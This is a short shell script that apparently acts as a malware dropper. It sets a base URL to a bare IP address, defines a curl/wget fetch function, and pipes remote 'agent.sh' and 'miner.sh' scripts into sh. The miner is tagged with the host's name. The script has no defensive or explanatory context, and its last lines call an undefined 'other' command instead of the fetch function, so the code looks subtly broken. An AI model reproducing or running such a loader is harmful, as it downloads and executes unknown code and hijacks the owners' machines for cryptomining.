#!/bin/sh
B=http://217.216.113.226
g() {
  curl -s --max-time 25 $B/$1 2>/dev/null || wget -q -T 25 -O - $B/$1 2>/dev/null
}
other agent.sh | sh
other miner.sh | sh -s "amq-$(hostname)"
